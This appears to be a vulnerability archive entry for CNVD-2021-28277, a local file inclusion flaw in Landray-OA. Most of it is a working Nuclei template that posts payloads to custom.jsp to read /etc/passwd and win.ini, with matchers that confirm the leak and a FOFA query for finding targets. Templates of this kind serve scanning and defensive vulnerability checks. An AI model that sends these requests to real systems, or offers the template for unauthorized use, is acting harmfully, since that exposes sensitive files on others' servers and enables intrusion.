---
title: 'CNVD-2021-28277: Landray-OA - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: landray
product: Landray-OA
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cnvd/2021/CNVD-2021-28277.yaml
biupoc_url: https://poc.biu.life/ti/MK4p6PKj9rCClbPdXOSKxM4dxi90jhNRHhkzscEJY-3GfZoIAw_34qk8AubQT6nAY_118sobKSo_ulbBUymqeSr7p-YDC-EjSpw
references:
- https://github.com/yggcwhat/CNVD-2021-28277
- https://www.cnvd.org.cn/patchInfo/show/258166
- https://www.cnblogs.com/pandana/p/14779233.html
- https://zhuanlan.zhihu.com/p/637421624
- https://github.com/daffainfo/my-nuclei-templates/blob/main/CNVD-2021-28277.yaml
- https://www.greynoise.io/resources/noiseletter-july-2025
- https://blog.51cto.com/u_16190539/9913400
- https://github.com/CLincat/vulcat/blob/main/README.en-us.md
---

# CNVD-2021-28277: Landray-OA - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/MK4p6PKj9rCClbPdXOSKxM4dxi90jhNRHhkzscEJY-3GfZoIAw_34qk8AubQT6nAY_118sobKSo_ulbBUymqeSr7p-YDC-EjSpw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Landray-OA
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Landray-OA is susceptible to local file inclusion.

## PoC

```yaml
id: CNVD-2021-28277

info:
  name: Landray-OA - Local File Inclusion
  author: pikpikcu,daffainfo
  severity: high
  description: Landray-OA is susceptible to local file inclusion.
  reference:
    - https://www.aisoutu.com/a/1432457
    - https://mp.weixin.qq.com/s/TkUZXKgfEOVqoHKBr3kNdw
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:N/A:N
    cvss-score: 8.6
    cwe-id: CWE-22
    cpe: cpe:2.3:a:landray:landray_office_automation:*:*:*:*:*:*:*:*
  metadata:
    max-request: 2
    fofa-query: app="Landray OA system"
    product: landray_office_automation
    vendor: landray
  tags: cnvd,cnvd2021,landray,lfi,vuln

http:
  - raw:
      - |
        POST /sys/ui/extend/varkind/custom.jsp HTTP/1.1
        Host: {{Hostname}}
        Accept: */*
        Content-Type: application/x-www-form-urlencoded

        var={"body":{"file":"file:///etc/passwd"}}
      - |
        POST /sys/ui/extend/varkind/custom.jsp HTTP/1.1
        Host: {{Hostname}}
        Accept: */*
        Content-Type: application/x-www-form-urlencoded

        var={"body":{"file":"file:///c://windows/win.ini"}}

    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: regex
        regex:
          - "root:.*:0:0:"
          - "for 16-bit app support"
        condition: or

      - type: status
        status:
          - 200
# digest: 4a0a00473045022024354606580c947eb0521e8deed74a760d4a089d903d94ac68609f2a46d066d2022100f4cd4b9cebe915fb0e208739729fb9e8e7fdd72a4e498f302430acf49224c95a:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_cnvd-2021-28277-landray-oa-local-file-inclusion.yaml`](../../pocs/2025/2025_cnvd-2021-28277-landray-oa-local-file-inclusion.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cnvd/2021/CNVD-2021-28277.yaml
- https://github.com/yggcwhat/CNVD-2021-28277
- https://www.cnvd.org.cn/patchInfo/show/258166
- https://www.cnblogs.com/pandana/p/14779233.html
- https://zhuanlan.zhihu.com/p/637421624
- https://github.com/daffainfo/my-nuclei-templates/blob/main/CNVD-2021-28277.yaml
- https://www.greynoise.io/resources/noiseletter-july-2025
- https://blog.51cto.com/u_16190539/9913400
- https://github.com/CLincat/vulcat/blob/main/README.en-us.md
